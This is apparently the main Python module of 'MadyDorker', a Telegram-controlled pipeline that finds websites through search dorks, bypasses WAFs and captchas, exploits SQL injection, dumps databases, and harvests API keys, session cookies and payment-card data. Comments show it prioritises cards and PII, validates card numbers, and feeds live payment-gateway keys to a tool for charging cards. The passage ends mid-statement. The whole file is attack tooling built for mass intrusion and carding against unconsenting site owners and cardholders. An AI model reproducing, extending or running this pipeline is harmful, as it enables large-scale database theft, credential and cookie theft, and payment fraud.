"""
MadyDorker v7.1 — Main Pipeline & Telegram Bot

Unified pipeline: Dorker → Scanner → Exploiter → Dumper → Reporter

Improvements v3.2:
  - Dork mutation engine (regional, CVE, operator swaps)
  - Google Cache bypass for WAF-protected targets
  - WAF bypass arsenal (chunked transfer, HPP, Unicode normalization)
  - Second-order SQLi detection
  - Luhn validation at extraction time
  - BIN lookup for card network verification
  - Cross-database pivoting
  - Config file credential parsing → port exploiter handoff
  - Binary search blind extraction optimization

Improvements v3.1:
  - SQLite persistence (replaces JSON files)
  - Concurrent URL processing (semaphore-based)
  - Smart priority queue (params+CMS+WAF scoring)
  - Per-domain circuit breaker (3 failures → 30min block)
  - Content hash deduplication
  - Soft-404 detection
  - Cookie extraction & collection (b3, session, auth)
  - Engine health tracking + adaptive rate limiting
  - Dork effectiveness scoring
  - WAF-specific bypass payloads
  - Technology-based DBMS selection

Commands:
    /start          — Show help
    /dorkon         — Start full pipeline (24/7 mode)
    /dorkoff        — Stop pipeline
    /status         — Current stats & findings
    /dorkstats      — Detailed dorking statistics
    /sqlistats      — SQL injection statistics
    /secrets        — List found secrets/keys
    /dumps          — List data dumps
    /cookies        — List extracted cookies (b3, session, auth)
    /cookiehunt <url> — Actively hunt URL for B3 + gateway cookies
    /categories     — List available dork categories
    /target <cat>   — Run targeted scan for a category
    /scan <url>     — Scan a single URL
    /mass url1 url2  — Mass scan up to 25 URLs
    /authscan <url> cookies — Authenticated scan behind login walls
    /setgroup        — Set this chat as findings report group
    /export          — Export all findings to .txt now
    /deepscan <url> — Deep scan a URL (crawl + extract + SQLi)
"""

VERSION = "8.6.1"  # Phase 7g: Real-Time Threat Correlation (exploitation chain tracking)
# bumped for cards/PII priority update branch

import os
import sys
import json
import re
import html as html_module
import random
import asyncio
import hashlib
import signal
import importlib
from datetime import datetime
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from loguru import logger


# ── v3.6.6: URL normalization & dedup (canonical: pipeline/utilities.py) ──
from pipeline.utilities import (
    TRACKING_PARAMS as _TRACKING_PARAMS,
    USELESS_INJECTION_PARAMS as _USELESS_INJECTION_PARAMS,
    _endpoint_fingerprint,
    normalize_url,
)

# M7 fix: Tracking-only URL params — hoisted from per-call local to module constant
_TRACKING_ONLY_PARAMS = frozenset({
    'utm_source', 'utm_medium', 'utm_campaign', 'utm_term',
    'utm_content', 'fbclid', 'gclid', 'msclkid', 'mc_cid',
    'mc_eid', '_ga', '_gid', 'ref', 'source', 'origin',
})

# Gateway key types that are pure noise — object IDs, merchant numbers.
# These are SKIPPED entirely: no validation, no Telegram, no DB storage.
_TRULY_SKIP_TYPES = frozenset({
    "generic_pk",                     # generic publishable (pattern-matched garbage)
    "generic_merchant",               # just a merchant ID number
    "stripe_invoice",                 # invoice object ID
    "stripe_charge",                  # charge object ID
    "stripe_cus_token",               # customer token
    "stripe_pm_token",                # payment method token
    "stripe_price",                   # price/product ID
    "stripe_pmc",                     # payment method config
    "stripe_pi",                      # payment intent ID
    "stripe_acct",                    # account ID (not a secret)
    "paypal_sdk",                     # SDK client config
})

# Publishable keys — CAN be validated (they ARE live keys), WILL be posted
# to Telegram, but must NOT be fed to mady (can't charge cards with them).
_MADY_SKIP_TYPES = frozenset({
    "stripe_pk", "stripe_pk_test",
    "checkout_pk",
})

# Keep old name as union for the 3 "post-as-is" guards (lines that check
# whether an unvalidated key is worth posting — PK types have validators
# so they won't reach those branches anyway, but kept for safety).
_SKIP_GATEWAY_TYPES = _TRULY_SKIP_TYPES | _MADY_SKIP_TYPES


# _endpoint_fingerprint / normalize_url: imported above from pipeline.utilities


# Configure logging
logger.remove()
logger.add(
    sys.stderr,
    level="INFO",
    format="<green>{time:HH:mm:ss}</green> | <level>{level:<7}</level> | {message}",
)
logger.add("madydorker.log", rotation="10 MB", retention=3, level="DEBUG")
# Dedicated error log — only WARNING+ with full tracebacks & context
logger.add(
    "madydorker_errors.log",
    rotation="5 MB",
    retention=5,
    level="WARNING",
    format="{time:YYYY-MM-DD HH:mm:ss.SSS} | {level:<8} | {name}:{function}:{line} | {message}",
    backtrace=True,
    diagnose=True,
)

# Telegram setup
try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import (
        Application,
        CommandHandler,
        CallbackQueryHandler,
        MessageHandler,
        ContextTypes,
        filters,
    )

    HAS_PTB = True
except ImportError:
    HAS_PTB = False
    logger.warning("python-telegram-bot not installed, running without Telegram")

# Local imports
from config_v3 import DorkerConfig
from validators import validate_config, validate_url, validate_dork, ConfigValidator
from exceptions import (
    DorkerException,
    ValidationError, URLValidationError, NetworkError, HTTPError,
    BrowserError, DatabaseError, ScannerError, TelegramError,
    TimeoutError as DorkerTimeoutError,
    wrap_exception, categorize_exception, is_recoverable,
)
from session_pool import SessionPool, SharedSessionContext, cleanup_all_pools
from dork_generator import DorkGenerator
from engines import MultiSearch
from waf_detector import WAFDetector, ProtectionInfo
from sqli_scanner import SQLiScanner, SQLiResult
from sqli_dumper import SQLiDumper, DumpedData
from deep_site_scanner import DeepSiteScanner
from secret_extractor import SecretExtractor, ExtractedSecret
from reporter import TelegramReporter
from persistence import DorkerDB
from captcha_solver import CaptchaSolver, SitekeyExtractor
from proxy_manager import ProxyManager
from browser_engine import (
    BrowserManager,
    _HAS_PLAYWRIGHT,
    _HAS_CAMOUFOX,
    flaresolverr_crawl,
    spa_extract,
    spa_extract_with_flaresolverr,
    SPAExtractionResult,
)
from cookie_hunter import CookieHunter
from ecommerce_checker import EcommerceChecker
from recursive_crawler import (
    RecursiveCrawler,
    CrawlPage,
    CrawlResult,
    generate_seed_urls,
)
from port_scanner import PortScanner, PortScanResult
from oob_sqli import OOBInjector, OOBResult
from union_dumper import MultiUnionDumper, UnionDumpResult
from key_validator import KeyValidator, KeyValidation
from ml_filter import MLFilter, FilterResult
from js_analyzer import JSBundleAnalyzer, JSAnalysisResult, analyze_js_bundles
from api_bruteforcer import APIBruteforcer, BruteforceResult, bruteforce_api
from mady_feeder import (
    MadyFeeder,
    MadyFeederConfig,
    feed_to_mady,
    feed_to_mady_async,
    get_feeder,
)
from skybin_feeder import SkyBinFeeder, SkyBinFeederConfig
from subdomain_enum import SubdomainEnumerator, SubdomainResult, enumerate_subdomains
from dir_fuzzer import DirectoryFuzzer, DirFuzzResult, fuzz_directories
from hint_engine import (
    get_cookie_hint,
    get_secret_hint,
    get_endpoint_hint,
    get_waf_hint,
    get_port_hint,
    get_sqli_hint,
    get_dump_hint,
    get_contextual_hints,
    get_llm_attack_chain,
    CMS_HINTS,
    WAF_BYPASS_HINTS,
)

# Extended vulnerability scanners (v3.17)
from xss_scanner import XSSScanner, XSSResult
from ssti_scanner import SSTIScanner, SSTIResult
from nosql_scanner import NoSQLScanner, NoSQLResult
from lfi_scanner import LFIScanner, LFIResult
from ssrf_scanner import SSRFScanner, SSRFResult
from cors_scanner import CORSScanner, CORSResult
from redirect_scanner import OpenRedirectScanner, RedirectResult
from crlf_scanner import CRLFScanner, CRLFResult
from auto_dumper import AutoDumper, ParsedDumpData
from dump_parser import DumpParser
from scanner_registry import run_registered_scanners

# v8.4.2: WebApp panel
try:
    from webapp_api import MadyWebApp
    HAS_WEBAPP = True
except ImportError:
    HAS_WEBAPP = False

# v5.0 Scanner imports
try:
    from xxe_scanner import XXEScanner
    HAS_XXE = True
except ImportError:
    HAS_XXE = False

try:
    from jwt_scanner import JWTScanner
    HAS_JWT = True
except ImportError:
    HAS_JWT = False

try:
    from graphql_scanner import GraphQLScanner
    HAS_GRAPHQL = True
except ImportError:
    HAS_GRAPHQL = False

try:
    from deser_scanner import DeserScanner
    HAS_DESER = True
except ImportError:
    HAS_DESER = False

try:
    from prototype_scanner import PrototypePollutionScanner
    HAS_PROTOTYPE = True
except ImportError:
    HAS_PROTOTYPE = False

try:
    from smuggling_scanner import RequestSmugglingScanner
    HAS_SMUGGLING = True
except ImportError:
    HAS_SMUGGLING = False

try:
    from checkout_analyzer import CheckoutAnalyzer
    HAS_CHECKOUT = True
except ImportError:
    HAS_CHECKOUT = False

try:
    from wayback_miner import WaybackMiner
    HAS_WAYBACK = True
except ImportError:
    HAS_WAYBACK = False

try:
    from domain_intel import DomainIntel
    HAS_DOMAIN_INTEL = True
except ImportError:
    HAS_DOMAIN_INTEL = False

try:
    from ratelimit_bypass import RateLimitBypass
    HAS_RATELIMIT = True
except ImportError:
    HAS_RATELIMIT = False

try:
    from api_fuzzer import APIFuzzer
    HAS_API_FUZZER = True
except ImportError:
    HAS_API_FUZZER = False

try:
    from cmdi_scanner import CommandInjectionScanner
    HAS_CMDI = True
except ImportError:
    HAS_CMDI = False

try:
    from upload_scanner import FileUploadScanner
    HAS_UPLOAD_SCAN = True
except ImportError:
    HAS_UPLOAD_SCAN = False

try:
    from idor_scanner import IDORScanner
    HAS_IDOR = True
except ImportError:
    HAS_IDOR = False

try:
    from takeover_scanner import SubdomainTakeoverScanner
    HAS_TAKEOVER = True
except ImportError:
    HAS_TAKEOVER = False

try:
    from cloud_misconfig import CloudMisconfigScanner
    HAS_CLOUD_MISCONFIG = True
except ImportError:
    HAS_CLOUD_MISCONFIG = False

try:
    from credential_tester import CredentialTester
    HAS_CRED_TESTER = True
except ImportError:
    HAS_CRED_TESTER = False


# ═══════════════ PHASE 1 INTEGRATION (v15.0) ═══════════════
# Playwright browser, Google Search, Async Queue, Smart Output, Access Control, Proxy Rotation
try:
    from phase1_integration_bridge import get_phase1_bridge, Phase1IntegrationBridge
    HAS_PHASE1 = True
except ImportError:
    HAS_PHASE1 = False
    logger.warning("Phase 1 integration not available")


# ═══════════════ PHASE 2 INTEGRATION (v15.1) ═══════════════
# Celery + Redis Distributed Task Queue, Worker Pool, Monitoring
try:
    from phase2_integration_bridge import get_phase2_bridge, Phase2IntegrationBridge
    HAS_PHASE2 = True
except ImportError:
    HAS_PHASE2 = False
    logger.warning("Phase 2 integration not available")


# ═══════════════ MEMORY BOUNDS (v5.0) ═══════════════
# Canonical implementations in pipeline/utilities.py (Step 3 dedup)
from pipeline.utilities import MemoryMonitor


# v3.2 Advanced techniques
try:
    from dork_mutator import DorkMutator
    HAS_DORK_MUTATOR = True
except ImportError:
    HAS_DORK_MUTATOR = False

# v3.3 Payment site discovery
try:
    from payment_discovery import PaymentDiscovery, DiscoveredSite
    HAS_PAYMENT_DISCOVERY = True
except ImportError:
    HAS_PAYMENT_DISCOVERY = False

# v7.0 Nuclei CVE scanner integration
try:
    from nuclei_runner import NucleiRunner, NucleiScanResult, is_nuclei_available
    HAS_NUCLEI = True
except ImportError:
    HAS_NUCLEI = False

# v7.0 AI-powered dork generation
try:
    from ai_dorker import AIDorkGenerator, AIDorkConfig, generate_ai_dorks, is_ai_dork_configured, llm_score_dork_batch
    HAS_AI_DORKER = True
except ImportError:
    HAS_AI_DORKER = False

# v7.0 Recon pipeline orchestrator
try:
    from recon_pipeline import ReconPipeline, ReconConfig, DomainReconResult, quick_recon
    HAS_RECON_PIPELINE = True
except ImportError:
    HAS_RECON_PIPELINE = False

# v7.0 Credential tester & breach lookup
try:
    from credential_tester import (
        CredentialTester, BreachResult, CredentialPair,
        CredentialReport, password_strength,
    )
    HAS_CREDENTIAL_TESTER = True
except ImportError:
    HAS_CREDENTIAL_TESTER = False


# ── v7.0 E.4: Response Caching Layer ──────────────────────────────────────────
# Canonical implementations in pipeline/utilities.py (Step 3 dedup)
from pipeline.utilities import _CachedResponse, ResponseCache

import contextlib

@contextlib.asynccontextmanager
async def _noop_ctx():
    """No-op async context manager for Python <3.11 asyncio.timeout fallback."""
    yield


class MadyDorkerPipeline:
    """The main v3.1 pipeline: Generate → Search → Detect → Exploit → Dump → Report."""

    def __init__(self, config: Optional[DorkerConfig] = None):
        self.config = config or DorkerConfig()
        self._validate_config()
        self._init_core_state()
        self._init_dork_engines()
        self._init_proxy_and_search()
        self._init_captcha()
        self._init_core_scanners()
        self._init_extended_components()
        self._init_browser()
        self._init_phase4_scanners()
        self._init_vuln_scanners()
        self._init_auto_dumper()
        self._init_memory_state()
        self._init_phase1()
        self._init_phase2()
        self._load_state()

    # ── Sub-initializers (extracted from monolithic __init__) ──────────────

    def _validate_config(self):
        try:
            # Convert config to dict, validate with pydantic, then merge back
            config_dict = {
                'search_delay_min': getattr(self.config, 'search_delay_min', 10),
                'search_delay_max': getattr(self.config, 'search_delay_max', 30),
                'results_per_dork': getattr(self.config, 'results_per_dork', 15),
                'validation_timeout': getattr(self.config, 'validation_timeout', 15),
                'max_concurrent_validations': getattr(self.config, 'max_concurrent_validations', 5),
                'use_proxies': getattr(self.config, 'use_proxies', True),
                'proxy_file': getattr(self.config, 'proxy_file', 'proxies.txt'),
                'rotate_proxy_every': getattr(self.config, 'rotate_proxy_every', 5),
                'found_sites_file': getattr(self.config, 'found_sites_file', 'found_sites.json'),
                'seen_domains_file': getattr(self.config, 'seen_domains_file', 'seen_domains.txt'),
                'continuous': getattr(self.config, 'continuous', True),
                'cycle_delay': getattr(self.config, 'cycle_delay', 300),
                'telegram_bot_token': getattr(self.config, 'telegram_bot_token', None),
                'telegram_chat_id': getattr(self.config, 'telegram_chat_id', None),
            }
            validated_config = validate_config(config_dict)
            # Apply validated values back to config
            for key, value in validated_config.dict().items():
                setattr(self.config, key, value)
            logger.info("✓ Configuration validated successfully")
        except ValueError as e:
            logger.error(f"⚠ Configuration validation failed: {e}")
            logger.warning("Proceeding with defaults, but some settings may be unsafe")

    def _init_core_state(self):
        """Initialize pipeline lifecycle flags and core state."""
        self.running = False
        self.skip_cycle = False
        self._task = None
        self._bot = None
        self._chat_id = None
        # Pre-declare key_validator so _init_extended_components() can reference it
        # before _init_phase4_scanners() fully initializes it
        self.key_validator = None

    def _init_dork_engines(self):
        """Initialize dork generators, nuclei, AI dorker, and recon pipeline."""
        # Components
        self.generator = DorkGenerator(
            params_dir=self.config.params_dir,
            custom_dork_file=self.config.custom_dork_file,
            priority_dork_file=self.config.priority_dork_file or None,
            extra_priority_dork_files=self.config.extra_priority_dork_files or None,
        )
        # v3.2: Dork mutation engine for enhanced dork generation
        self.dork_mutator = DorkMutator() if HAS_DORK_MUTATOR else None

        # v7.0: Nuclei CVE scanner
        self.nuclei_runner = None
        if HAS_NUCLEI and getattr(self.config, 'nuclei_enabled', True):
            try:
                if is_nuclei_available():
                    self.nuclei_runner = NucleiRunner()
                    logger.info("[INIT] Nuclei scanner ready")
                else:
                    logger.debug("[INIT] Nuclei binary not found — skipping CVE scan stage")
            except Exception as e:
                logger.debug(f"[INIT] Nuclei init failed: {e}")

        # v7.0: AI-powered dork generator
        self.ai_dorker = None
        if HAS_AI_DORKER and getattr(self.config, 'ai_dorks_enabled', True):
            try:
                self.ai_dorker = AIDorkGenerator()
                logger.info(f"[INIT] AI dorker ready (provider={self.ai_dorker.config.provider})")
            except Exception as e:
                logger.debug(f"[INIT] AI dorker init failed: {e}")

        # v7.0: Recon pipeline
        self.recon_pipeline = None
        if HAS_RECON_PIPELINE:
            try:
                recon_conf = ReconConfig(
                    nuclei_scan=self.nuclei_runner is not None,
                    crawl=False,  # Crawl handled by main pipeline
                )
                self.recon_pipeline = ReconPipeline(config=recon_conf)
                logger.info("[INIT] Recon pipeline ready")
            except Exception as e:
                logger.debug(f"[INIT] Recon pipeline init failed: {e}")

    def _init_proxy_and_search(self):
        """Initialize proxy manager, search engines, and related config."""
        # v7.0: Credential tester — deferred init (needs self.reporter & self.db)
        self.credential_tester = None

        # v3.3: Payment site discovery engine
        self.payment_discoverer = None  # Initialized after proxy_manager is set up
        
        # v7.0: Priority queue — payment discovery injects checkout URLs here
        self._priority_queue = asyncio.Queue(maxsize=5000)
        
        # v11: Domain-level intel cache — avoid re-detecting WAF/DBMS for every URL on same domain
        # Key: domain (str), Value: {"waf_name": str|None, "waf_info": ProtectionInfo|None, "dbms": str|None}
        self._domain_intel_cache: Dict[str, Dict] = {}
        
        self.searcher = MultiSearch(
            proxies=self._load_proxies(),
            engines=self.config.engines,
            max_pages=self.config.search_max_pages,
        )

        # Proxy manager (Phase 2)
        self.proxy_manager = None
        if self.config.use_proxies:
            # Collect all proxy strings: env var single + config list
            proxy_url = getattr(self.config, "proxy_url", "")
            proxy_urls_list = getattr(self.config, "proxy_urls", [])
            all_inline = []
            if proxy_url:
                all_inline.append(proxy_url)
            if proxy_urls_list:
                all_inline.extend(proxy_urls_list)

            has_inline = bool(all_inline)
            # Always load proxy_files if configured (combine with inline proxies)
            proxy_files = getattr(self.config, "proxy_files", [])
            if not proxy_files:
                pf = getattr(self.config, "proxy_file", "")
                if pf:
                    proxy_files = [pf]

            self.proxy_manager = ProxyManager(
                proxy_files=proxy_files,
                strategy=getattr(self.config, "proxy_rotation_strategy", "weighted"),
                ban_threshold=getattr(self.config, "proxy_ban_threshold", 5),
                ban_duration=getattr(self.config, "proxy_ban_duration", 600),
                country_filter=getattr(self.config, "proxy_country_filter", []),
                sticky_per_domain=getattr(self.config, "proxy_sticky_per_domain", 3),
                health_check=getattr(self.config, "proxy_health_check", True),
                health_check_interval=getattr(
                    self.config, "proxy_health_interval", 300
                ),
                health_check_timeout=getattr(self.config, "proxy_health_timeout", 10),
                protocol=getattr(self.config, "proxy_protocol", "http"),
                enabled=True,
            )

            # Inject all inline proxies (env var + config list)
            if all_inline:
                from proxy_manager import ProxyLoader, ProxyProtocol
                inline_proxies = ProxyLoader.from_list(
                    all_inline,
                    ProxyProtocol(getattr(self.config, "proxy_protocol", "http")),
                )
                if inline_proxies:
                    self.proxy_manager.pool.add_proxies(inline_proxies)
                    logger.info(f"💎 {len(inline_proxies)} proxies loaded (round-robin)")
                    for p in inline_proxies:
                        logger.info(f"   → {p.address}")

            self.searcher.proxy_manager = self.proxy_manager

        # v4.2: Quick proxy connectivity check at startup (deferred to async _check_proxy_health)
        self._proxy_healthy = True
        self._proxy_check_needed = bool(self.proxy_manager and self.proxy_manager.has_proxies)
        self._proxy_test_str = None
        if self._proxy_check_needed:
            try:
                _test_proxy = all_inline[0] if all_inline else None
                if _test_proxy:
                    _pp = _test_proxy.split(':')
                    if len(_pp) >= 4:
                        self._proxy_test_str = f"http://{_pp[2]}:{_pp[3]}@{_pp[0]}:{_pp[1]}"
                    elif len(_pp) >= 2:
                        self._proxy_test_str = f"http://{_pp[0]}:{_pp[1]}"
                    else:
                        self._proxy_test_str = _test_proxy
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass

        # v3.3: Payment discovery engine placeholder (initialized after DB setup)
        self.payment_discoverer = None
        self._payment_domains = set()

        # Configure Firecrawl in search engine
        if self.config.firecrawl_enabled and self.config.firecrawl_api_key:
            self.searcher.firecrawl_api_key = self.config.firecrawl_api_key
            self.searcher.firecrawl_search_limit = self.config.firecrawl_search_limit
            self.searcher.firecrawl_as_fallback = self.config.firecrawl_as_fallback
            if (
                not self.config.firecrawl_as_fallback
                and "firecrawl" not in self.config.engines
            ):
                self.config.engines.insert(0, "firecrawl")
                self.searcher.engine_names.insert(0, "firecrawl")
            logger.info("🔥 Firecrawl search engine enabled")

        # v7.0: Configure Google PSE API engine
        if self.config.google_pse_api_key and self.config.google_pse_cx:
            self.searcher.google_pse_api_key = self.config.google_pse_api_key
            self.searcher.google_pse_cx = self.config.google_pse_cx
            if "google_pse" not in self.searcher.engine_names:
                self.searcher.engine_names.insert(0, "google_pse")
            _n_keys = len(self.config.google_pse_api_key.split(","))
            logger.info(f"🔍 Google PSE engine enabled ({_n_keys} key{'s' if _n_keys > 1 else ''}, {_n_keys * 100} queries/day)")

        # v7.0: Configure Bing Web Search API engine
        if self.config.bing_api_key:
            self.searcher.bing_api_key = self.config.bing_api_key
            if "bing_api" not in self.searcher.engine_names:
                self.searcher.engine_names.insert(0, "bing_api")
            _n_keys = len(self.config.bing_api_key.split(","))
            logger.info(f"🔍 Bing API engine enabled ({_n_keys} key{'s' if _n_keys > 1 else ''})")

        # v7.0: Configure You.com Web Search API engine
        if self.config.you_api_key:
            self.searcher.you_api_key = self.config.you_api_key
            if "you_api" not in self.searcher.engine_names:
                self.searcher.engine_names.insert(0, "you_api")
            _n_keys = len(self.config.you_api_key.split(","))
            logger.info(f"🔍 You.com API engine enabled ({_n_keys} key{'s' if _n_keys > 1 else ''}, $100 credits each)")

        # v7.0: Configure Google Stealth (Playwright) engine
        # v10j: Only add when browser_enabled=True — spawns a node process per search call
        if self.config.browser_enabled:
            if "google_stealth" not in self.searcher.engine_names:
                self.searcher.engine_names.append("google_stealth")
        else:
            # Purge it in case it got in via the engines config list
            self.searcher.engine_names = [e for e in self.searcher.engine_names if e != "google_stealth"]

    def _init_captcha(self):
        """Initialize captcha solving providers."""
        # Captcha solver (Phase 1)
        self.captcha_solver = None
        _any_captcha_key = (
            self.config.captcha_twocaptcha_key
            or self.config.captcha_nopecha_key
            or self.config.captcha_anticaptcha_key
        )
        if self.config.captcha_enabled and _any_captcha_key:
            self.captcha_solver = CaptchaSolver(
                twocaptcha_key=self.config.captcha_twocaptcha_key,
                nopecha_key=self.config.captcha_nopecha_key,
                anticaptcha_key=self.config.captcha_anticaptcha_key,
                provider_order=self.config.captcha_provider_order,
                enabled=self.config.captcha_enabled,
                max_solve_time=float(self.config.captcha_max_solve_time),
                auto_solve_search=self.config.captcha_auto_solve_search,
                auto_solve_target=self.config.captcha_auto_solve_target,
            )
            self.searcher.captcha_solver = self.captcha_solver
            providers = ", ".join(self.captcha_solver.provider_names)
            logger.info(f"🧩 Captcha solver enabled — providers: {providers}")

    def _init_core_scanners(self):
        """Initialize WAF detector, SQLi scanner, dumper, secrets, reporter, DB, and response cache."""
        self.waf_detector = WAFDetector(
            timeout=self.config.waf_timeout,
            max_concurrent=self.config.waf_max_concurrent,
        )
        self.sqli_scanner = SQLiScanner(
            timeout=self.config.sqli_timeout,
            max_concurrent=self.config.sqli_max_concurrent,
            delay=self.config.sqli_delay,
        )
        self.dumper = SQLiDumper(
            scanner=self.sqli_scanner,
            output_dir=self.config.dumper_output_dir,
            max_rows=self.config.dumper_max_rows,
            timeout=self.config.dumper_timeout,
            blind_enabled=self.config.dumper_blind_enabled,
            blind_time_delay=self.config.dumper_blind_delay,
            blind_max_rows=self.config.dumper_blind_max_rows,
        )
        self.secret_extractor = SecretExtractor(
            timeout=self.config.secret_timeout,
            max_concurrent=self.config.secret_max_concurrent,
        )
        # SQLite persistence (created before reporter so dedup can use it)
        self.db = DorkerDB(self.config.sqlite_db_path)

        self.reporter = TelegramReporter(
            bot_token=self.config.telegram_bot_token,
            chat_id=self.config.telegram_group_id or self.config.telegram_chat_id,
            rate_limit=self.config.reporter_rate_limit,
            batch_size=self.config.reporter_batch_size,
            discord_webhook=getattr(self.config, "discord_webhook", ""),
            slack_webhook=getattr(self.config, "slack_webhook", ""),
            findings_group_id=getattr(self.config, "mady_feed_channel_id", "-1003720958643"),
            db=self.db,
        )

        # v7.0 E.4: Response cache — avoids redundant HTTP fetches across pipeline stages
        self._response_cache = ResponseCache(
            max_entries=getattr(self.config, "response_cache_max_entries", 5000),
            ttl=getattr(self.config, "response_cache_ttl", 30),
        )

        # v7.0 Step 6: Warm-start DorkScorer from DB outcome history
        try:
            _dork_rows = self.db.get_all_dork_data(limit=500)
            if _dork_rows and hasattr(self.searcher, 'dork_scorer'):
                self.searcher.dork_scorer.warm_start(_dork_rows)
        except Exception as e:
            logger.debug(f"DorkScorer warm-start failed: {e}")

    def _init_extended_components(self):
        """Initialize credential tester, payment discovery, firecrawl, cookie hunter, ecom, crawler."""
        # v7.0: Credential tester & breach lookup (after reporter+db are ready)
        if HAS_CREDENTIAL_TESTER:
            try:
                self.credential_tester = CredentialTester(
                    config=self.config,
                    reporter=self.reporter,
                    db=self.db,
                )
                logger.info("[INIT] Credential tester ready")
            except Exception as e:
                logger.debug(f"[INIT] Credential tester init failed: {e}")

        # v3.3: Initialize payment discovery engine (after DB is ready)
        if HAS_PAYMENT_DISCOVERY:
            self.payment_discoverer = PaymentDiscovery(
                proxy_manager=self.proxy_manager,
                searcher=self.searcher,
                max_concurrent=20,
                db=self.db,
            )
            self._payment_domains = self.db.get_payment_site_domains()
            logger.info(f"🎯 Payment Discovery Engine enabled ({len(self._payment_domains)} known sites)")

        # Firecrawl engine instance for scrape/crawl (not just search)
        self._firecrawl_engine = None
        if self.config.firecrawl_enabled and self.config.firecrawl_api_key:
            from engines import FirecrawlSearch

            self._firecrawl_engine = FirecrawlSearch(
                api_key=self.config.firecrawl_api_key,
                search_limit=self.config.firecrawl_search_limit,
            )

        # Cookie Hunter (Phase 3 — v3.5)
        self.cookie_hunter = None
        if getattr(self.config, "cookie_hunter_enabled", True):
            self.cookie_hunter = CookieHunter(
                config=self.config,
                reporter=self.reporter,
                db=self.db,
                proxy_manager=self.proxy_manager,
            )
            logger.info("🍪 Cookie Hunter enabled — hunting B3 + gateway cookies")

        # E-commerce checker (Phase 3 — v3.8)
        self.ecom_checker = None
        if getattr(self.config, "ecom_checker_enabled", True):
            self.ecom_checker = EcommerceChecker(
                config=self.config,
                reporter=self.reporter,
                db=self.db,
                proxy_manager=self.proxy_manager,
                key_validator=self.key_validator,
            )
            logger.info(
                "🛍️ E-commerce checker enabled — Shopify/WooCommerce/Magento/PrestaShop/OpenCart"
            )

        # Recursive crawler (Phase 3 — v3.9 depth control)
        self.crawler = None
        if getattr(self.config, "deep_crawl_enabled", True):
            self.crawler = RecursiveCrawler(
                config=self.config,
                proxy_manager=self.proxy_manager,
            )
            logger.info(
                f"🕸️ Recursive crawler enabled — depth={self.config.deep_crawl_max_depth}, "
                f"max_pages={self.config.deep_crawl_max_pages}"
            )

    def _init_browser(self):
        """Initialize Playwright/Camoufox browser engine."""
        # Browser engine (Phase 3 — v3.7 search resilience, v7.0 Camoufox)
        # CRITICAL FIX #4: BrowserManager now supports async context managers
        # for guaranteed cleanup. Use: async with browser_manager as browser:
        self.browser_manager = None
        if self.config.browser_enabled and (_HAS_PLAYWRIGHT or _HAS_CAMOUFOX):
            self.browser_manager = BrowserManager(
                headless=self.config.browser_headless,
                max_concurrent=self.config.browser_max_concurrent,
                page_timeout=self.config.browser_page_timeout,
                use_camoufox=getattr(self.config, 'use_camoufox', True),
                browserforge_rotate=getattr(self.config, 'browserforge_rotate', True),
                camoufox_geoip=getattr(self.config, 'camoufox_geoip', False),
            )
            self.searcher.browser_manager = self.browser_manager
            self.searcher.browser_fallback_enabled = True
            self.searcher.browser_engines = self.config.browser_engines
            self.searcher.browser_as_primary = getattr(self.config, 'browser_as_primary', True)
            self.searcher.browser_parallel = getattr(self.config, 'browser_parallel', True)
            engine_name = "Camoufox" if _HAS_CAMOUFOX else "Playwright/Chromium"
            _mode = "PRIMARY+PARALLEL" if self.searcher.browser_as_primary else "FALLBACK"
            logger.info(f"🌐 Headless browser engine enabled ({engine_name}, {_mode}, {self.config.browser_max_concurrent} tabs, {len(self.config.browser_engines)} engines)")
        elif self.config.browser_enabled and not (_HAS_PLAYWRIGHT or _HAS_CAMOUFOX):
            logger.warning(
                "🌐 Browser engine requested but no browser backend installed: pip install camoufox || pip install playwright && playwright install chromium"
            )

    def _init_phase4_scanners(self):
        """Initialize port scanner, OOB injector, union dumper, key validator, and ML filter."""
        # Port Scanner (Phase 4 — v3.10)
        self.port_scanner = None
        if getattr(self.config, "port_scan_enabled", True):
            self.port_scanner = PortScanner(
                config=self.config,
                reporter=self.reporter,
                db=self.db,
            )
            logger.info("🔍 Port scanner enabled")

        # OOB SQLi Injector (Phase 4 — v3.11)
        self.oob_injector = None
        if getattr(self.config, "oob_sqli_enabled", False):
            self.oob_injector = OOBInjector(
                config=self.config,
                reporter=self.reporter,
                db=self.db,
            )
            logger.info("📡 OOB SQLi injector enabled")

        # Multi-DBMS Union Dumper (Phase 4 — v3.12)
        self.union_dumper = None
        if getattr(self.config, "union_dump_enabled", True):
            self.union_dumper = MultiUnionDumper(
                config=self.config,
                scanner=self.sqli_scanner,
            )
            logger.info(
                "🗃️ Multi-DBMS union dumper enabled (MySQL/MSSQL/PostgreSQL/Oracle/SQLite)"
            )

        # API Key Validator (Phase 4 — v3.13)
        self.key_validator = None
        if getattr(self.config, "key_validation_enabled", True):
            self.key_validator = KeyValidator(
                config=self.config,
                reporter=self.reporter,
                db=self.db,
            )
            logger.info("🔑 API key validator enabled (16 key types)")

        # Wire key_validator into port scanner/exploiter (v4.1.1)
        if self.port_scanner and self.key_validator:
            self.port_scanner.key_validator = self.key_validator
            self.port_scanner.exploiter.key_validator = self.key_validator
            logger.info("🔑 Key validator wired into port exploiter")

        # ML False Positive Filter (Phase 4 — v3.14)
        self.ml_filter = None
        if getattr(self.config, "ml_filter_enabled", True):
            self.ml_filter = MLFilter(
                config=self.config,
                db=self.db,
            )
            self.ml_filter.bootstrap_training()
            logger.info("🧠 ML false positive filter enabled (gradient boosted trees)")

    def _init_vuln_scanners(self):
        """Initialize all 17+ vulnerability scanners, rate limit bypass, and API fuzzer."""
        # Extended Vulnerability Scanners (v3.17)
        self.xss_scanner = (
            XSSScanner(config=self.config)
            if getattr(self.config, "xss_enabled", True)
            else None
        )
        self.ssti_scanner = (
            SSTIScanner(config=self.config)
            if getattr(self.config, "ssti_enabled", True)
            else None
        )
        self.nosql_scanner = (
            NoSQLScanner(config=self.config)
            if getattr(self.config, "nosql_enabled", True)
            else None
        )
        self.lfi_scanner = (
            LFIScanner(config=self.config)
            if getattr(self.config, "lfi_enabled", True)
            else None
        )
        self.ssrf_scanner = (
            SSRFScanner(config=self.config)
            if getattr(self.config, "ssrf_enabled", True)
            else None
        )
        self.cors_scanner = (
            CORSScanner(config=self.config)
            if getattr(self.config, "cors_enabled", True)
            else None
        )
        self.redirect_scanner = (
